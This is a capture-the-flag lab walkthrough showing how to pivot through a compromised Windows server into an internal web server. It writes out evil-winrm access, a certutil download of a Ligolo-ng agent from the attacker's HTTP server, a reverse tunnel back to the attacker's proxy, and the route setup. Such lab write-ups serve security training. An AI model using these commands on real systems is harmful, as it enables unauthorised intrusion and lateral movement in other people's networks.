## Hack Smarter: PivotSmarter (Easy) Walkthrough

    Challenge Overview
    Objective: You have discovered credentials for a Windows Server. Your attack machine cannot directly reach the internal Web Server. 
    You must compromise the Windows Server, use it as a pivot point to route traffic to the internal web server, discover the login page, and retrieve the flag.


Targets:

    Windows Server: ws.lab (10.1.95.213)
    Web Server: web.lab (10.1.222.89)

Credentials Provided:

    Windows Server: j.smith : HackSmarter123
    Web Server: t.ramsbey : HackSmarter123321123

#### Step 1: Initial Access & Enumeration
The first step is to connect to the Windows Server using the provided credentials. We use evil-winrm to get a shell.

    evil-winrm -i ws.lab -u j.smith -p 'HackSmarter123'

![alt text](image.png)

Result:
We successfully obtain a PowerShell session on the Windows Server.

    powershell
    Info: Establishing connection to remote endpoint
    Info: Connection successful
    *Evil-WinRM* PS C:\Users\j.smith\Documents>

#### Step 2: Transferring the Pivot Agent
Download proxy and again ligolo: https://github.com/nicocha30/ligolo-ng/releases/tag/v0.8.2 
To pivot, we will use Ligolo-ng, a modern, lightweight tunneling tool. We need to upload the Ligolo agent.exe to the Windows server.

First, on the Kali attack machine, we host the agent.exe using a Python HTTP server:
Command (Kali):

    python3 -m http.server 8888

Next, from the evil-winrm session, we use certutil to download the agent to the Windows Server:
Command (Windows):

    powershell
    certutil -urlcache -split -f http://10.200.136.99:8888/agent.exe C:\Users\j.smith\Documents\agent.exe

![alt text](image-1.png)

#### Step 3: Setting up the Ligolo-ng Pivot
We need to set up the tunnel. This requires a TUN interface on our Kali machine and starting the Ligolo proxy.

1. Create the TUN interface and add routes (Kali):
Note: We add a route for 10.1.222.0/24 since this is the internal network subnet where the web server resides.

    sudo ip tuntap add user $(whoami) mode tun ligolo
    sudo ip link set ligolo up
    sudo ip route add 10.1.222.0/24 dev ligolo
    sudo ip route add 240.0.0.1 dev ligolo

2. Start the Ligolo Proxy (Kali):

    sudo ./proxy -selfcert

3. Run the Agent (Windows):
In the evil-winrm session, execute the agent and point it to your Kali tun0 IP (10.200.136.99 in this case):

    powershell
    .\agent.exe -connect 10.200.136.99:11601 --ignore-cert

![alt text](image-2.png)

4. Activate the Tunnel (Kali Proxy Console):
Once the agent connects, you will see a session prompt in the Proxy terminal.

    ligolo-ng » INFO[0011] Agent joined. id=02ffcaf7215f name="EC2AMAZ-IIE0STR\\j.smith@EC2AMAZ-IIE0STR" remote="10.1.95.213:49745"

    ligolo-ng » session
    ? Specify a session : 1 - EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR - 10.1.95.213:49745 - 02ffcaf7215f

    [Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » start
    INFO[0014] Starting tunnel to EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR (02ffcaf7215f)

![alt text](image-3.png)

#### Step 4: Accessing the Internal Web Server
Now that the tunnel is active and our routes are set, our Kali machine can communicate directly with the internal web server (10.1.222.89), effectively bypassing the original network restrictions.

We can verify connectivity using curl:
Command:

    curl -v --connect-timeout 5 http://10.1.222.89


Open a web browser and navigate to the web server IP: http://10.1.222.89/login.html

#### Step 5: Capturing the Flag
On the login page, enter the provided Web Server credentials:

Username: t.ramsbey

Password: HackSmarter123321123
![alt text](image-4.png)
![alt text](image-5.png)